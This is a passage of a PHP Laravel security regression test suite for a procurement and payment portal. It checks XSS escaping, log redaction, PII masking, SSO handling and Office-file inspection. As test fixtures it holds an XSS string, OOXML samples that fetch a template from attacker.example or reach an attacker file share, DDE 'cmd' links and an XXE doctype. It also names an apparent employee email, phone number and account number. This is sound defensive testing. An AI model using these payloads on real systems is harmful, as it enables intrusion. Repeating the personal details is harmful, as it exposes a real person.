<?php

namespace Tests\Feature\Security;

use App\Exceptions\BusinessRuleArgumentException;
use App\Exports\PaymentBatchDrpExport;
use App\Exports\PaymentBatchTransferExport;
use App\Exports\PurchaseOrderDetailExport;
use App\Logging\RedactSensitiveDataTap;
use App\Models\AuthReconnectGrant;
use App\Models\AuthRememberToken;
use App\Models\ExchangeRate;
use App\Models\ExportJob;
use App\Models\LocalInvoice;
use App\Models\LocalInvoiceVerification;
use App\Models\LocalInvoiceVoucher;
use App\Models\PaymentBatch;
use App\Models\PaymentGroup;
use App\Models\PaymentItem;
use App\Models\PaymentVoucher;
use App\Models\Supplier;
use App\Models\SupplierBankAccount;
use App\Models\SupplierRegistrationAccess;
use App\Models\SupplierRegistrationAttempt;
use App\Models\SupplierScope;
use App\Models\User;
use App\Services\Auth\TwoFactorService;
use App\Services\FileSecurity\NativeArchiveInspector;
use App\Services\FileSecurity\OleContainerInspector;
use App\Services\LocalInvoice\InvoiceVerificationService;
use App\Services\Negotiation\AuditContext;
use App\Services\Payment\ManualPaymentVoucherService;
use App\Services\Payment\PaymentBatchService;
use App\Services\Payment\PaymentExecutionService;
use App\Support\ExportDispatcher;
use Database\Seeders\DatabaseSeeder;
use Database\Seeders\EmployeePortalAccountSeeder;
use Database\Seeders\HistoricalProcurementSeeder;
use Database\Seeders\LocalInvoiceSampleSeeder;
use Database\Seeders\LocalProcurementDummySeeder;
use Database\Seeders\MaterialProcurementDummySeeder;
use Database\Seeders\ProductionDummySeeder;
use Database\Seeders\SampleDataSeeder;
use Database\Seeders\StressTestSeeder;
use Database\Seeders\ThreeWayMatchDemoSeeder;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Queue;
use Illuminate\Support\Facades\RateLimiter;
use Illuminate\Support\Str;
use Illuminate\Validation\ValidationException;
use Laravel\Passport\ClientRepository;
use Monolog\Level;
use Monolog\LogRecord;
use phpseclib4\Crypt\RSA;
use RuntimeException;
use Tests\TestCase;
use ZipArchive;

class QuickWinsSecurityRegressionTest extends TestCase
{
    use RefreshDatabase;

    /** @var list<string> */
    private array $tempPaths = [];

    protected function tearDown(): void
    {
        foreach ($this->tempPaths as $path) {
            if (is_file($path)) {
                @unlink($path);
            }
        }

        parent::tearDown();
    }

    public function test_qw1_sec_401_supplier_registration_edit_escapes_company_title_with_js_directive(): void
    {
        $user = User::factory()->create([
            'role' => 'supplier',
            'is_active' => false,
            'account_status' => User::ACCOUNT_STATUS_PENDING,
        ]);
        $maliciousTitle = "O'Brien' + alert(1) + '";
        $supplier = Supplier::create([
            'user_id' => $user->id,
            'company_title' => $maliciousTitle,
            'company_name' => 'PT Test Escaping',
            'address' => 'Jl. Industri 1',
            'phone' => '021-123456',
            'npwp' => '01.234.567.8-901.000',
            'nib' => '1234567890123',
            'is_pkp' => false,
        ]);
        SupplierBankAccount::create([
            'supplier_id' => $user->id,
            'bank_name' => 'BCA',
            'account_number' => '1234567890',
            'account_holder_name' => 'PT Test Escaping',
            'status' => SupplierBankAccount::STATUS_PENDING,
        ]);
        $attempt = SupplierRegistrationAttempt::create([
            'user_id' => $user->id,
            'attempt_number' => 1,
            'status' => SupplierRegistrationAttempt::STATUS_REVISION,
            'submission_snapshot' => [],
            'submission_checksum' => hash('sha256', 'sec401'),
            'submitted_at' => now(),
            'revision_notes' => 'Perbaiki data',
        ]);
        $access = SupplierRegistrationAccess::create([
            'user_id' => $user->id,
            'registration_reference' => 'REG-SEC401-001',
            'token_hash' => hash('sha256', 'secret-access-key-001'),
            'latest_attempt_id' => $attempt->id,
            'expires_at' => now()->addDays(7),
        ]);

        $response = $this->withSession([
            'registration_access_id' => $access->id,
            'registration_user_id' => $user->id,
            'registration_cycle_reference' => $access->registration_reference,
        ])->get(route('supplier.registration.edit'));

        $response->assertOk();
        $html = $response->getContent();
        $this->assertStringNotContainsString("companyTitle: 'O&#039;Brien", $html);
        $this->assertStringContainsString('x-data="adasiRegistrationEdit"', $html);
        $this->assertStringContainsString('&quot;companyTitle&quot;:&quot;O&#039;Brien&#039; + alert(1) + &#039;&quot;', $html);
        $this->assertStringContainsString('&quot;isOtherTitle&quot;:true', $html);
        $this->assertNotNull($supplier->id);
    }

    public function test_qw2_sec_501_502_non_production_seeders_refuse_to_run_in_production(): void
    {
        $seeders = [
            DatabaseSeeder::class,
            EmployeePortalAccountSeeder::class,
            LocalInvoiceSampleSeeder::class,
            MaterialProcurementDummySeeder::class,
            ProductionDummySeeder::class,
            ThreeWayMatchDemoSeeder::class,
            StressTestSeeder::class,
            HistoricalProcurementSeeder::class,
            LocalProcurementDummySeeder::class,
            SampleDataSeeder::class,
        ];

        $previousEnv = $this->app['env'];
        $this->app['env'] = 'production';

        try {
            foreach ($seeders as $seederClass) {
                try {
                    $this->app->call([$this->app->make($seederClass), 'run']);
                    $this->fail("{$seederClass} must throw RuntimeException in production.");
                } catch (RuntimeException $exception) {
                    $this->assertStringContainsString('production', strtolower($exception->getMessage()));
                }
            }
        } finally {
            $this->app['env'] = $previousEnv;
        }
    }

    public function test_qw3_sec_505_509_htaccess_hardens_static_assets_and_blocks_sensitive_extensions(): void
    {
        $htaccess = (string) file_get_contents(base_path('public/.htaccess'));

        $this->assertMatchesRegularExpression('/^Options -Indexes$/m', $htaccess);
        $this->assertMatchesRegularExpression('/^ServerSignature Off$/m', $htaccess);
        $this->assertStringContainsString('Header always set X-Content-Type-Options "nosniff"', $htaccess);
        $this->assertStringContainsString('Header always unset X-Powered-By', $htaccess);
        $this->assertStringContainsString('zip|tar|gz|tgz|7z|rar|sql|sqlite|log|bak|orig|old|swp|patch|diff|py|sh|yml|yaml|md', $htaccess);
        $this->assertStringContainsString('RewriteRule ^(?:assets|build|storage)/.*\.(?:php[0-9]?|phtml|phar)$ - [F,L,NC]', $htaccess);
        $this->assertStringContainsString('RewriteRule ^build/manifest\.json$ - [F,L,NC]', $htaccess);
    }

    public function test_login_validation_keeps_only_form_identifiers_in_old_input(): void
    {
        $this->from(route('login'))->post(route('login.store'), [
            'email' => 'example@example.test',
            'remember' => '1',
            'extra' => ['value' => 'dummy'],
        ])->assertSessionHasErrors('password')
            ->assertSessionHas('_old_input', ['email' => 'example@example.test', 'remember' => '1']);
    }

    public function test_registration_access_validation_discards_non_string_reference(): void
    {
        $this->from(route('supplier.registration.access-form'))
            ->post(route('supplier.registration.access'), [
                'reference' => ['value' => 'dummy'],
                'access_key' => 'dummy',
            ])->assertSessionHasErrors('reference')
            ->assertSessionHas('_old_input', []);
    }

    public function test_qw4_sec_508_102_registration_access_does_not_flash_access_key_and_audits_failures(): void
    {
        $response = $this->from(route('supplier.registration.access-form'))
            ->post(route('supplier.registration.access'), [
                'reference' => 'REG-NONEXISTENT-999',
                'access_key' => 'SUPER-SECRET-KEY-12345',
                'password' => 'dummy',
                'extra' => 'dummy',
            ]);

        $response->assertRedirect(route('supplier.registration.access-form'));
        $oldInput = session('_old_input', []);
        $this->assertSame(['reference' => 'REG-NONEXISTENT-999'], $oldInput);

        $this->assertDatabaseHas('auth_audit_logs', [
            'event' => 'registration_access_failed',
        ]);
        $audit = DB::table('auth_audit_logs')->where('event', 'registration_access_failed')->first();
        $this->assertNotNull($audit);
        $this->assertStringNotContainsString('SUPER-SECRET-KEY-12345', (string) $audit->metadata);
        $this->assertSame('REG-NONEXISTENT-999', json_decode((string) $audit->metadata, true)['reference'] ?? null);
    }

    public function test_qw4_sec_508_two_factor_validation_does_not_flash_code_into_session(): void
    {
        $user = User::factory()->create(['role' => 'admin']);
        $user->forceFill([
            'two_factor_secret' => app(TwoFactorService::class)->authenticator()->generateSecretKey(32),
            'two_factor_recovery_codes' => [],
            'two_factor_confirmed_at' => now(),
        ])->saveQuietly();

        $response = $this->from('/two-factor-challenge')
            ->withSession([
                TwoFactorService::PENDING_LOGIN_KEY => [
                    'user_id' => $user->id,
                    'remember' => false,
                    'started_at' => now()->timestamp,
                    'auth_session_version' => (int) $user->auth_session_version,
                    'role' => $user->role,
                    'supplier_scopes' => [],
                ],
            ])
            ->post(route('two-factor.challenge.store'), [
                'code' => str_repeat('1', 33),
                'extra' => 'dummy',
            ]);

        $response->assertRedirect('/two-factor-challenge');
        $response->assertSessionHasErrors('code');
        $this->assertSame([], session('_old_input'));
    }

    public function test_qw5_sec_316_export_concurrency_limit_applies_to_non_list_exports(): void
    {
        Queue::fake();
        config(['exports.max_concurrent_per_user' => 2]);

        $admin = User::factory()->create([
            'role' => 'admin',
            'is_active' => true,
            'account_status' => User::ACCOUNT_STATUS_ACTIVE,
        ]);
        $this->actingAs($admin);

        ExportDispatcher::dispatch('Detail 1', PurchaseOrderDetailExport::class, [1], 'd1.xlsx');
        ExportDispatcher::dispatch('Detail 2', PurchaseOrderDetailExport::class, [2], 'd2.xlsx');

        $this->assertSame(2, ExportJob::where('user_id', $admin->id)->count());

        $this->expectException(ValidationException::class);
        ExportDispatcher::dispatch('Detail 3', PurchaseOrderDetailExport::class, [3], 'd3.xlsx');
    }

    public function test_qw5_sec_326_deactivated_finance_actor_cannot_run_drp_or_transfer_exports(): void
    {
        $inactiveFinance = User::factory()->create([
            'role' => 'finance',
            'is_active' => false,
            'account_status' => User::ACCOUNT_STATUS_REJECTED,
        ]);

        foreach ([
            new PaymentBatchDrpExport($inactiveFinance->id, [1]),
            new PaymentBatchTransferExport($inactiveFinance->id, [1]),
        ] as $export) {
            try {
                $export->generateWorkbook('noop.xlsx', 'private');
                $this->fail($export::class.' must reject an ineligible actor.');
            } catch (RuntimeException $exception) {
                $this->assertStringContainsString('Unauthorized actor', $exception->getMessage());
            }
        }
    }

    public function test_qw6_sec_317_320_print_list_report_enforces_cell_byte_rate_limits_and_dompdf_config(): void
    {
        $this->assertFalse(config('dompdf.options.enable_php'));
        $this->assertFalse(config('dompdf.options.enable_javascript'));
        $this->assertFalse(config('dompdf.options.enable_remote'));
        $this->assertSame(realpath(base_path()), config('dompdf.options.chroot'));
        $this->assertArrayNotHasKey('http://', config('dompdf.options.allowed_protocols', []));
        $this->assertArrayNotHasKey('https://', config('dompdf.options.allowed_protocols', []));

        $user = User::factory()->create(['role' => 'purchasing']);
        RateLimiter::clear('print-list-report');

        // Exceeds MAX_TOTAL_CELLS (6000): 200 rows x 31 cols = 6200 cells.
        $columns = array_fill(0, 31, ['label' => 'Col', 'align' => 'left']);
        $rows = array_fill(0, 200, array_fill(0, 31, 'x'));
        $this->actingAs($user)->postJson(route('print-preview.list-report'), [
            'title' => 'Too Many Cells',
            'paper' => 'a4',
            'orientation' => 'landscape',
            'lines' => true,
            'columns' => $columns,
            'rows' => $rows,
        ])->assertUnprocessable()->assertJsonValidationErrors('rows');

        // Exceeds MAX_TOTAL_BYTES (512 KB): 500 rows x 2 cols x 600 bytes = 600 KB.
        $this->actingAs($user)->postJson(route('print-preview.list-report'), [
            'title' => 'Too Large',
            'paper' => 'a4',
            'orientation' => 'portrait',
            'lines' => true,
            'columns' => [['label' => 'A', 'align' => 'left'], ['label' => 'B', 'align' => 'left']],
            'rows' => array_fill(0, 500, [str_repeat('a', 600), str_repeat('b', 600)]),
        ])->assertUnprocessable()->assertJsonValidationErrors('rows');

        // Rate limit: fresh user gets 15/min allowed, 16th returns 429.
        $rateUser = User::factory()->create(['role' => 'purchasing']);
        $payload = [
            'title' => 'Rate Test',
            'paper' => 'a4',
            'orientation' => 'portrait',
            'lines' => true,
            'columns' => [['label' => 'A', 'align' => 'left']],
            'rows' => [['1']],
        ];
        for ($i = 0; $i < 15; $i++) {
            $this->actingAs($rateUser)->postJson(route('print-preview.list-report'), $payload)->assertStatus(200);
        }
        $this->actingAs($rateUser)->postJson(route('print-preview.list-report'), $payload)->assertStatus(429);
    }

    public function test_qw7_sec_123_124_masks_supplier_bank_and_npwp_for_ga_and_purchasing_only(): void
    {
        $finance = User::factory()->create(['role' => 'finance', 'is_active' => true, 'account_status' => User::ACCOUNT_STATUS_ACTIVE]);
        $purchasing = User::factory()->create(['role' => 'purchasing', 'is_active' => true, 'account_status' => User::ACCOUNT_STATUS_ACTIVE]);
        $ga = User::factory()->create(['role' => 'ga', 'is_active' => true, 'account_status' => User::ACCOUNT_STATUS_ACTIVE]);
        $supplier = User::factory()->create(['role' => 'supplier', 'is_active' => true, 'account_status' => User::ACCOUNT_STATUS_ACTIVE]);

        SupplierScope::create(['supplier_id' => $supplier->id, 'scope' => 'local']);
        Supplier::create([
            'user_id' => $supplier->id,
            'company_name' => 'PT Rahasia Pajak',
            'npwp' => '01.234.567.8-901.234',
            'vendor_category' => 'Barang',
        ]);
        SupplierBankAccount::create([
            'supplier_id' => $supplier->id,
            'bank_name' => 'BCA',
            'account_number' => '8881239876',
            'account_holder_name' => 'PT Rahasia Pajak',
            'status' => SupplierBankAccount::STATUS_VERIFIED,
            'verified_by' => $finance->id,
            'verified_at' => now(),
            'activated_at' => now(),
        ]);

        $service = app(ManualPaymentVoucherService::class);

        $financeOptions = $service->formOptions(null, $finance);
        $this->assertSame('01.234.567.8-901.234', $financeOptions['supplierMap'][$supplier->hash]['npwp']);
        $this->assertSame('8881239876', $financeOptions['supplierMap'][$supplier->hash]['account_number']);

        foreach ([$purchasing, $ga] as $actor) {
            $options = $service->formOptions(null, $actor);
            $entry = $options['supplierMap'][$supplier->hash];
            $option = collect($options['supplierOptions'])->firstWhere('value', $supplier->hash);

            $this->assertSame('******9876', $entry['account_number']);
            $this->assertStringEndsWith('1.234', $entry['npwp']);
            $this->assertStringNotContainsString('01.234.567.8-901.234', $entry['npwp']);
            $this->assertStringNotContainsString('8881239876', $option['sublabel']);
            $this->assertStringNotContainsString('8881239876', $option['searchKeywords']);
            $this->assertStringNotContainsString('01.234.567.8-901.234', $option['searchKeywords']);
        }
    }

    public function test_qw7_sec_123_ineligible_staff_cannot_manage_payment_vouchers(): void
    {
        $suspendedFinance = User::factory()->create([
            'role' => 'finance',
            'is_active' => true,
            'account_status' => User::ACCOUNT_STATUS_REJECTED,
        ]);
        $voucher = PaymentVoucher::create([
            'voucher_number' => 'VC/2612/9001',
            'voucher_date' => '2026-12-23',
            'source_department' => PaymentVoucher::DEPT_FINANCE,
            'payee_type' => PaymentVoucher::PAYEE_MANUAL,
            'payee_name_snapshot' => 'PT Test',
            'bank_name_snapshot' => 'BCA',
            'bank_account_snapshot' => '1234567890',
            'bank_account_holder_snapshot' => 'PT Test',
            'payment_method' => PaymentVoucher::METHOD_BANK,
            'description' => 'Test',
            'dpp_amount' => '1000.00',
            'ppn_amount' => '0.00',
            'pph_amount' => '0.00',
            'bank_fee' => '0.00',
            'net_amount' => '1000.00',
            'terbilang_snapshot' => 'Seribu Rupiah',
            'status' => PaymentVoucher::STATUS_FINAL,
            'created_by' => $suspendedFinance->id,
            'issued_at' => now(),
        ]);

        $this->assertFalse($suspendedFinance->can('view', $voucher));
        $this->assertFalse($suspendedFinance->can('void', $voucher));
    }

    public function test_qw8_sec_303_native_archive_inspector_blocks_ooxml_active_content_and_allows_https_hyperlinks(): void
    {
        $inspector = app(NativeArchiveInspector::class);

        $badArchives = [
            'macrosheet' => [
                '[Content_Types].xml' => '<Types/>',
                'xl/macrosheets/sheet1.xml' => '<xm:macrosheet/>',
            ],
            'vbaData' => [
                '[Content_Types].xml' => '<Types/>',
                'word/vbaData.xml' => '<wne:vbaSuppData/>',
            ],
            'vbaSignature' => [
                '[Content_Types].xml' => '<Types/>',
                'xl/vbaProjectSignature.bin' => 'sig',
            ],
            'externalTemplate' => [
                '[Content_Types].xml' => '<Types/>',
                'word/_rels/settings.xml.rels' => '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://attacker.example/evil.dotm" TargetMode="External"/></Relationships>',
            ],
            'percentEncodedVba' => [
                '[Content_Types].xml' => '<Types/>',
                'xl/_rels/workbook.xml.rels' => '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/office/2006/relationships/vba" Target="vba%50roject.bin"/></Relationships>',
            ],
            'ddeLink' => [
                '[Content_Types].xml' => '<Types/>',
                'xl/externalLinks/externalLink1.xml' => '<externalLink><ddeLink ddeService="cmd"/></externalLink>',
            ],
            'ddeElementDirect' => [
                '[Content_Types].xml' => '<Types/>',
                'xl/workbook.xml' => '<workbook><ddeLink ddeService="cmd"/></workbook>',
            ],
            'vmlDoctype' => [
                '[Content_Types].xml' => '<Types/>',
                'xl/drawings/vmlDrawing1.vml' => '<!DOCTYPE foo [<!ENTITY xxe "bad">]><xml/>',
            ],
            'fileHyperlink' => [
                '[Content_Types].xml' => '<Types/>',
                'xl/worksheets/_rels/sheet1.xml.rels' => '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="file://///attacker/share" TargetMode="External"/></Relationships>',
            ],
        ];

        foreach ($badArchives as $case => $entries) {
            $path = $this->makeZip($entries);
            try {
                $inspector->inspectOffice($path, 'xlsx', 'office');
                $this->fail("OOXML bypass case '{$case}' must be rejected.");
            } catch (ValidationException) {
                $this->assertTrue(true);
            }
        }

        $safeHyperlink = $this->makeZip([
            '[Content_Types].xml' => '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/></Types>',
            '_rels/.rels' => '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.com/docs" TargetMode="External"/></Relationships>',
            'xl/workbook.xml' => '<?xml version="1.0"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheets><sheet name="Sheet1" sheetId="1"/></sheets></workbook>',
        ]);
        $inspector->inspectOffice($safeHyperlink, 'xlsx', 'office');
        $this->assertTrue(true);
    }

    public function test_qw8_sec_304_ole_container_inspector_rejects_macro_and_encrypted_entries(): void
    {
        $inspector = app(OleContainerInspector::class);

        foreach (['_VBA_PROJECT_CUR', 'Macros', 'ObjectPool', "\x01Ole10Native", 'EncryptedPackage'] as $forbiddenName) {
            $path = $this->makeMinimalOle('Workbook', $forbiddenName, $forbiddenName === '_VBA_PROJECT_CUR' || $forbiddenName === 'Macros' || $forbiddenName === 'ObjectPool' ? 1 : 2);
            try {
                $inspector->inspect($path, 'xls');
                $this->fail("OLE container containing '{$forbiddenName}' must be rejected.");
            } catch (ValidationException) {
                $this->assertTrue(true);
            }
        }
    }

    public function test_qw9_sec_218_225_219_201_finance_actor_reason_and_decimal_validation(): void
    {
        $finance = User::factory()->create(['role' => 'finance', 'is_active' => true, 'account_status' => User::ACCOUNT_STATUS_ACTIVE]);
        $purchasing = User::factory()->create(['role' => 'purchasing', 'is_active' => true, 'account_status' => User::ACCOUNT_STATUS_ACTIVE]);
        $inactiveFinance = User::factory()->create(['role' => 'finance', 'is_active' => false, 'account_status' => User::ACCOUNT_STATUS_ACTIVE]);
        $supplier = User::factory()->create(['role' => 'supplier', 'is_active' => true, 'account_status' => User::ACCOUNT_STATUS_ACTIVE]);

        // SEC-218: removeItem rejects non-finance & deactivated finance actors.
        $batch = PaymentBatch::create([
            'batch_number' => 'DRP-2026-99001',
            'batch_type' => PaymentBatch::TYPE_SUPPLIER,
            'status' => PaymentBatch::STATUS_DRAFT,
            'created_by' => $finance->id,
        ]);
        $group = PaymentGroup::create([
            'payment_batch_id' => $batch->id,
            'payee_type' => 'supplier',
            'payee_id' => $supplier->id,
            'payee_name' => 'PT Test',
            'bank_name' => 'BCA',
            'account_number' => '123456',
            'account_holder_name' => 'PT Test',
            'subtotal_amount' => '1000.00',
            'bank_fee' => '0.00',
            'net_payment_amount' => '1000.00',
            'status' => PaymentGroup::STATUS_UNPAID,
        ]);
        $invoice = LocalInvoice::create([
            'supplier_id' => $supplier->id,
            'submission_number' => 'SUB-QW9',
            'invoice_number' => 'INV-QW9',
            'po_number' => 'PO-QW9',
            'invoice_date' => '2026-12-01',
            'invoice_amount' => '1000.00',
            'tax_amount' => '0.00',
            'status' => LocalInvoice::STATUS_READY_TO_PAY,
            'submitted_at' => now(),
        ]);
        $item = PaymentItem::create([
            'payment_group_id' => $group->id,
            'payable_type' => LocalInvoice::class,
            'payable_id' => $invoice->id,
            'amount' => '1000.00',
            'status' => PaymentItem::STATUS_ACTIVE,
        ]);

        foreach ([$purchasing, $inactiveFinance] as $unauthorized) {
            try {
                app(PaymentBatchService::class)->removeItem($item, $unauthorized, 'Attempted removal');
                $this->fail('PaymentBatchService::removeItem must reject unauthorized actor.');
            } catch (BusinessRuleArgumentException) {
                $this->assertTrue(true);
            }
        }

        // SEC-225: markEntireBatchPaid rejects underpayment without explicit correction_reason.
        $batch->update(['status' => PaymentBatch::STATUS_FINALIZED, 'finalized_by' => $finance->id, 'finalized_at' => now()]);
        LocalInvoiceVoucher::create([
            'local_invoice_id' => $invoice->id,
            'payment_batch_id' => $batch->id,
            'payment_group_id' => $group->id,
            'payment_item_id' => $item->id,
            'voucher_number' => 'VC/2612/9901',
            'voucher_date' => '2026-12-20',
            'payment_method' => LocalInvoiceVoucher::METHOD_BANK,
            'status' => LocalInvoiceVoucher::STATUS_FINAL,
            'supplier_name_snapshot' => 'PT Test',
            'bank_name_snapshot' => 'BCA',
            'bank_account_snapshot' => '123456',
            'bank_account_holder_snapshot' => 'PT Test',
            'invoice_number_snapshot' => 'INV-QW9',
            'po_number_snapshot' => 'PO-QW9',
            'gr_references_snapshot' => 'GR-QW9',
            'dpp_snapshot' => '1000.00',
            'ppn_snapshot' => '0.00',
            'pph_snapshot' => '0.00',
            'net_payable_snapshot' => '1000.00',
            'amount' => '1000.00',
            'terbilang_snapshot' => 'Seribu Rupiah',
            'finalized_by' => $finance->id,
            'finalized_at' => now(),
        ]);
        try {
            app(PaymentExecutionService::class)->markEntireBatchPaid($batch, [
                'transfer_reference' => 'TRF-UNDER-1',
                'transfer_date' => '2026-12-20',
                'custom_amounts' => [$item->id => '900.00'],
            ], $finance);
            $this->fail('markEntireBatchPaid must require explicit correction_reason on underpayment.');
        } catch (ValidationException $exception) {
            $this->assertArrayHasKey('correction_reason', $exception->errors());
        }

        // SEC-219: scientific notation rejected at HTTP and service layer.
        $verifyInvoice = LocalInvoice::create([
            'supplier_id' => $supplier->id,
            'submission_number' => 'SUB-QW9B',
            'invoice_number' => 'INV-QW9B',
            'po_number' => 'PO-QW9B',
            'invoice_date' => '2026-12-01',
            'invoice_amount' => '100000.00',
            'tax_amount' => '11000.00',
            'status' => LocalInvoice::STATUS_UNDER_VERIFICATION,
            'submitted_at' => now(),
        ]);
        LocalInvoiceVerification::create([
            'local_invoice_id' => $verifyInvoice->id,
            'revision_number' => 1,
            'is_section_a_passed' => true,
        ]);

        $this->actingAs($finance)->postJson(route('finance.invoices.verify-section-b', $verifyInvoice), [
            'ppn_status' => 'TIDAK_SESUAI',
            'verified_ppn' => '1e5',
            'tax_notes' => 'Scientific notation test',
        ])->assertUnprocessable()->assertJsonValidationErrors('verified_ppn');

        try {
            app(InvoiceVerificationService::class)->verifySectionB($verifyInvoice, [
                'ppn_status' => 'TIDAK_SESUAI',
                'verified_ppn' => '1e5',
                'tax_notes' => 'Service layer check',
            ], $finance);
            $this->fail('InvoiceVerificationService must reject scientific notation.');
        } catch (BusinessRuleArgumentException) {
            $this->assertTrue(true);
        }

        // SEC-201: ExchangeRateController & ExchangeRate::recordFromRequest reject scientific notation & overflow.
        $admin = User::factory()->create(['role' => 'admin', 'is_active' => true, 'account_status' => User::ACCOUNT_STATUS_ACTIVE]);
        $this->actingAs($admin)->postJson(route('admin.exchange-rates.store'), [
            'currency' => 'USD',
            'rate_to_idr' => '1e5',
            'valid_from' => '2026-12-23',
        ])->assertUnprocessable()->assertJsonValidationErrors('rate_to_idr');

        $this->actingAs($admin)->postJson(route('admin.exchange-rates.store'), [
            'currency' => 'USD',
            'rate_to_idr' => '9999999999999',
            'valid_from' => '2026-12-23',
        ])->assertUnprocessable()->assertJsonValidationErrors('rate_to_idr');

        $rateRequest = Request::create('/admin/kurs', 'POST', [
            'currency' => 'USD',
            'rate_to_idr' => '1.6e4',
        ]);
        try {
            ExchangeRate::recordFromRequest($rateRequest, $admin->id);
            $this->fail('ExchangeRate::recordFromRequest must reject scientific notation.');
        } catch (ValidationException $exception) {
            $this->assertArrayHasKey('rate_to_idr', $exception->errors());
        }
    }

    public function test_qw10_sec_110_sso_subject_mismatch_revokes_reconnect_grants_and_remember_tokens(): void
    {
        RSA::forceEngine('PHP');
        try {
            $privateKey = RSA::createKey(2048);
        } finally {
            RSA::forceEngine();
        }
        config([
            'passport.private_key' => $privateKey->toString('PKCS8'),
            'passport.public_key' => $privateKey->getPublicKey()->toString('PKCS8'),
            'sso.enabled' => true,
            'sso.state_prefix' => 'ADASI',
            'sso.transaction_ttl_seconds' => 600,
            'sso.max_pending_transactions' => 5,
            'sso.scope' => 'openid',
            'ui.auth_splash.enabled' => false,
        ]);
        $client = app(ClientRepository::class)->createAuthorizationCodeGrantClient(
            'ADASI Portal',
            [route('sso.callback')],
            confidential: false,
        );
        config(['sso.client_id' => (string) $client->getKey()]);

        $subject = User::factory()->create(['role' => 'admin']);
        $other = User::factory()->create(['role' => 'admin']);

        AuthReconnectGrant::create([
            'user_id' => $other->id,
            'token_hash' => hash('sha256', Str::random(32)),
            'session_id' => 'other-active-session',
            'device_hash' => str_repeat('a', 64),
            'auth_session_version' => (int) $other->auth_session_version,
            'sso_authenticated' => true,
            'issued_at' => now(),
            'expires_at' => now()->addHours(8),
        ]);
        AuthRememberToken::create([
            'user_id' => $other->id,
            'token_hash' => hash('sha256', Str::random(32)),
            'session_id' => 'other-active-session',
            'last_used_at' => now(),
            'expires_at' => now()->addDays(30),
        ]);

        $startResponse = $this->get('/login')->assertRedirect();
        $authorizeUrl = $startResponse->headers->get('Location');
        parse_str((string) parse_url((string) $authorizeUrl, PHP_URL_QUERY), $authQuery);
        $state = $authQuery['state'];
        $transactions = session('sso.transactions', []);
        $this->assertArrayHasKey($state, $transactions);

        $issueResponse = $this->actingAs($subject)->get($authorizeUrl)->assertRedirect();
        parse_str((string) parse_url((string) $issueResponse->headers->get('Location'), PHP_URL_QUERY), $callbackQuery);

        $this->actingAs($other)
            ->withSession(['sso.transactions' => $transactions])
            ->get(route('sso.callback', ['state' => $state, 'code' => $callbackQuery['code']]))
            ->assertRedirect(route('login'));

        $this->assertGuest();
        $this->assertDatabaseHas('auth_audit_logs', ['event' => 'sso_subject_mismatch']);
        $this->assertSame(0, AuthReconnectGrant::where('user_id', $other->id)->whereNull('revoked_at')->count());
        $this->assertSame(0, AuthRememberToken::where('user_id', $other->id)->count());
    }

    public function test_qw10_sec_507_510_512_config_pii_audit_context_and_log_redaction(): void
    {
        // SEC-507: no personal employee PII in config defaults or .env.example.
        $serializedFinance = json_encode(config('finance.adasi_refund_account'), JSON_THROW_ON_ERROR);
        $this->assertStringNotContainsString('raihan.ramadhan@astra-daido.co.id', $serializedFinance);
        $this->assertStringNotContainsString('082136753958', $serializedFinance);
        $this->assertStringNotContainsString('5220310053', (string) config('finance.transfer_debit_account'));
        $this->assertStringNotContainsString('raihan.ramadhan@astra-daido.co.id', (string) config('support.supplier_email'));
        $this->assertStringNotContainsString('082136753958', (string) config('support.supplier_whatsapp'));

        $envExample = (string) file_get_contents(base_path('.env.example'));
        $this->assertStringNotContainsString('raihan.ramadhan@astra-daido.co.id', $envExample);
        $this->assertStringNotContainsString('082136753958', $envExample);
        $this->assertStringContainsString('NEGOTIATION_WORKSPACE_ENABLED=false', $envExample);

        // SEC-510: AuditContext never falls back to APP_KEY when NEGOTIATION_AUDIT_KEY is blank.
        config(['negotiation.audit.key' => '', 'app.key' => 'base64:'.base64_encode(random_bytes(32))]);
        $request = Request::create('/negotiations/test', 'POST');
        $session = app('session.store');
        $session->setId('session-id-without-audit-key');
        $request->setLaravelSession($session);
        $context = AuditContext::fromRequest($request);
        $this->assertNull($context->sessionRef);

        // SEC-512: file log channels enforce 0640 permissions and sensitive redaction tap.
        foreach (['single', 'daily', 'queue'] as $channel) {
            $this->assertSame(0640, config("logging.channels.{$channel}.permission"));
            $this->assertContains(RedactSensitiveDataTap::class, config("logging.channels.{$channel}.tap", []));
        }
        $this->assertSame(0640, config('logging.channels.emergency.permission'));

        $tap = new RedactSensitiveDataTap;
        $record = new LogRecord(
            datetime: new \DateTimeImmutable,
            channel: 'test',
            level: Level::Warning,
            message: 'Auth header Bearer super.secret.jwt leaked',
            context: [
                'password' => 'hunter2',
                'access_key' => 'reg-key-secret',
                'account_number' => '8881234567',
                'npwp' => '01.234.567.8-901.000',
                'nested' => ['api_token' => 'tok_123', 'safe_note' => 'keep me'],
            ],
        );
        $redacted = $tap->redactRecord($record);
        $this->assertStringNotContainsString('super.secret.jwt', $redacted->message);
        $this->assertStringContainsString('Bearer [REDACTED]', $redacted->message);
        $this->assertSame('[REDACTED]', $redacted->context['password']);
        $this->assertSame('[REDACTED]', $redacted->context['access_key']);
        $this->assertSame('[REDACTED]', $redacted->context['account_number']);
        $this->assertSame('[REDACTED]', $redacted->context['npwp']);
        $this->assertSame('[REDACTED]', $redacted->context['nested']['api_token']);
        $this->assertSame('keep me', $redacted->context['nested']['safe_note']);
    }

    /**
     * @param  array<string, string>  $entries
     */
    private function makeZip(array $entries): string
    {
        $path = tempnam(sys_get_temp_dir(), 'adasi-qw-zip-');
